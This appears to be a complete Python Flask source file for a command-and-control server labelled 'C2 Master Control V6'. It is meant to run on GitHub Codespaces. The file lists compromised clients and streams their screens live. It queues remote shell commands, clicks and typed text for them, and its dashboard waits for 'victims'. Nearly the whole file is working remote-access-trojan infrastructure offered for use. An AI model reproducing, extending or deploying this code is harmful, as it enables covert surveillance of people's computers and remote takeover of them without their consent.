import os
import time
import json
import threading
import base64
from flask import Flask, render_template_string, request, Response, jsonify
from waitress import serve

# --- Configuration ---
# Strong password for your dashboard (Optional)
DASHBOARD_PASSWORD = "Admin_Password_123"

# GitHub Codespaces usually uses port 8080 or 5000
LISTEN_PORT = 8080

app = Flask(__name__)

# Global storage for connected clients
clients = {}

# --- HTML Dashboard Template ---
DASHBOARD_HTML = """
<!DOCTYPE html>
<html>
<head>
    <title>C2 Master Control V6 - GitHub Codespaces Live</title>
    <style>
        body { background: #050505; color: #00ff00; font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; margin: 0; padding: 20px; }
        .container { max-width: 1300px; margin: auto; }
        h1 { border-bottom: 2px solid #00ff00; padding-bottom: 15px; text-shadow: 0 0 15px #00ff00; font-size: 28px; }
        .client-card { background: #111; border: 1px solid #222; padding: 20px; margin-bottom: 15px; border-radius: 8px; display: flex; justify-content: space-between; align-items: center; transition: 0.3s; }
        .client-card:hover { border-color: #00ff00; box-shadow: 0 0 20px #00ff0022; }
        .info { flex-grow: 1; line-height: 1.6; }
        .btn { background: #00ff00; color: black; border: none; padding: 12px 25px; cursor: pointer; font-weight: bold; border-radius: 5px; text-decoration: none; font-size: 14px; }
        .btn:hover { background: #00cc00; transform: translateY(-2px); box-shadow: 0 5px 15px rgba(0,255,0,0.3); }
        .modal { display: none; position: fixed; z-index: 1000; left: 0; top: 0; width: 100%; height: 100%; background: rgba(0,0,0,0.98); }
        .modal-content { margin: 1% auto; width: 95%; text-align: center; }
        #live-screen { max-width: 100%; border: 3px solid #00ff00; border-radius: 5px; cursor: crosshair; box-shadow: 0 0 30px rgba(0,255,0,0.1); }
        .controls { margin-top: 15px; background: #1a1a1a; padding: 20px; border-radius: 10px; display: flex; justify-content: center; gap: 15px; align-items: center; border: 1px solid #333; }
        input[type="text"] { background: #000; color: #00ff00; border: 1px solid #00ff00; padding: 10px; border-radius: 5px; outline: none; }
        .status-tag { background: #00ff00; color: black; padding: 2px 8px; border-radius: 3px; font-size: 12px; font-weight: bold; margin-right: 10px; }
    </style>
</head>
<body>
    <div class="container">
        <h1>🛡️ C2 MASTER CONTROL CENTER V6 (CODESPACES LIVE)</h1>
        <div id="client-list">
            <p style="color: #888;">Scanning for active connections in the cloud...</p>
        </div>
    </div>

    <div id="remoteModal" class="modal">
        <div class="modal-content">
            <h2 id="modal-title" style="color: #00ff00; margin-bottom: 10px;">Live Remote Control</h2>
            <img id="live-screen" src="" onmousedown="sendClick(event)">
            <div class="controls">
                <button class="btn" style="background: #ff4444;" onclick="closeModal()">DISCONNECT</button>
                <button class="btn" id="ghost-btn" onclick="toggleGhost()">GHOST MODE: ON</button>
                <input type="text" id="shell-cmd" placeholder="Enter shell command..." style="width: 350px;">
                <button class="btn" onclick="sendShell()">EXECUTE</button>
                <input type="text" id="type-text" placeholder="Type text..." style="width: 150px;">
                <button class="btn" onclick="sendType()">TYPE</button>
            </div>
        </div>
    </div>

    <script>
        let activeClientId = null;
        let ghostMode = true;

        function updateClients() {
            fetch('/api/clients').then(r => r.json()).then(data => {
                const list = document.getElementById('client-list');
                list.innerHTML = '';
                if (Object.keys(data).length === 0) {
                    list.innerHTML = '<p style="color: #888;">No active connections. Waiting for victims...</p>';
                    return;
                }
                for (const id in data) {
                    const c = data[id];
                    const card = document.createElement('div');
                    card.className = 'client-card';
                    card.innerHTML = `
                        <div class="info">
                            <span class="status-tag">ONLINE</span>
                            <strong>ID: ${id}</strong> | User: ${c.info.user} | IP: ${c.info.ip} | OS: ${c.info.os}<br>
                            <small style="color: #666;">Resolution: ${c.info.resolution} | Last Seen: ${new Date(c.last_seen * 1000).toLocaleTimeString()}</small>
                        </div>
                        <button class="btn" onclick="openRemote('${id}')">CONTROL LIVE</button>
                    `;
                    list.appendChild(card);
                }
            });
        }

        function openRemote(id) {
            activeClientId = id;
            document.getElementById('modal-title').innerText = "Live Control: " + id;
            document.getElementById('remoteModal').style.display = 'block';
            document.getElementById('live-screen').src = '/api/stream/' + id;
        }

        function closeModal() {
            document.getElementById('remoteModal').style.display = 'none';
            document.getElementById('live-screen').src = '';
            activeClientId = null;
        }

        function sendClick(event) {
            if (!activeClientId) return;
            const img = document.getElementById('live-screen');
            const rect = img.getBoundingClientRect();
            const x = Math.round((event.clientX - rect.left) * (1920 / rect.width));
            const y = Math.round((event.clientY - rect.top) * (1080 / rect.height));
            fetch(`/api/command/${activeClientId}?type=click&x=${x}&y=${y}&ghost=${ghostMode}`);
        }

        function sendShell() {
            const cmd = document.getElementById('shell-cmd').value;
            fetch(`/api/command/${activeClientId}?type=shell&cmd=${btoa(cmd)}`);
            document.getElementById('shell-cmd').value = '';
        }

        function sendType() {
            const text = document.getElementById('type-text').value;
            fetch(`/api/command/${activeClientId}?type=type&text=${btoa(text)}`);
            document.getElementById('type-text').value = '';
        }

        function toggleGhost() {
            ghostMode = !ghostMode;
            document.getElementById('ghost-btn').innerText = "GHOST MODE: " + (ghostMode ? "ON" : "OFF");
            document.getElementById('ghost-btn').style.background = ghostMode ? "#00ff00" : "#ffaa00";
        }

        setInterval(updateClients, 3000);
    </script>
</body>
</html>
"""

@app.route('/')
def dashboard():
    return render_template_string(DASHBOARD_HTML)

@app.route('/api/clients')
def get_clients():
    now = time.time()
    active_clients = {id: c for id, c in clients.items() if now - c['last_seen'] < 30}
    return jsonify(active_clients)

@app.route('/api/report', methods=['POST'])
def report():
    data = request.json
    client_id = data.get('id')
    if client_id:
        clients[client_id] = {
            'info': data.get('info'),
            'last_seen': time.time(),
            'commands': clients.get(client_id, {}).get('commands', [])
        }
    return "OK"

@app.route('/api/stream_upload/<client_id>', methods=['POST'])
def stream_upload(client_id):
    if client_id in clients:
        clients[client_id]['stream_data'] = request.data
    return "OK"

@app.route('/api/stream/<client_id>')
def stream_view(client_id):
    def generate():
        while True:
            if client_id in clients and 'stream_data' in clients[client_id]:
                frame = clients[client_id]['stream_data']
                yield (b'--frame\r\n'
                       b'Content-Type: image/jpeg\r\n\r\n' + frame + b'\r\n')
            time.sleep(0.1)
    return Response(generate(), mimetype='multipart/x-mixed-replace; boundary=frame')

@app.route('/api/command/<client_id>')
def add_command(client_id):
    cmd_type = request.args.get('type')
    if client_id in clients:
        cmd = {
            'type': cmd_type,
            'x': request.args.get('x'),
            'y': request.args.get('y'),
            'ghost': request.args.get('ghost'),
            'cmd': request.args.get('cmd'),
            'text': request.args.get('text')
        }
        clients[client_id]['commands'].append(cmd)
    return "OK"

@app.route('/api/get_commands/<client_id>')
def get_commands(client_id):
    if client_id in clients:
        cmds = clients[client_id]['commands']
        clients[client_id]['commands'] = []
        return jsonify(cmds)
    return jsonify([])

if __name__ == '__main__':
    print(f"🚀 C2 Master Server V6 starting on port {LISTEN_PORT}...")
    # Use Waitress for production-grade serving in Codespaces
    serve(app, host='0.0.0.0', port=LISTEN_PORT)
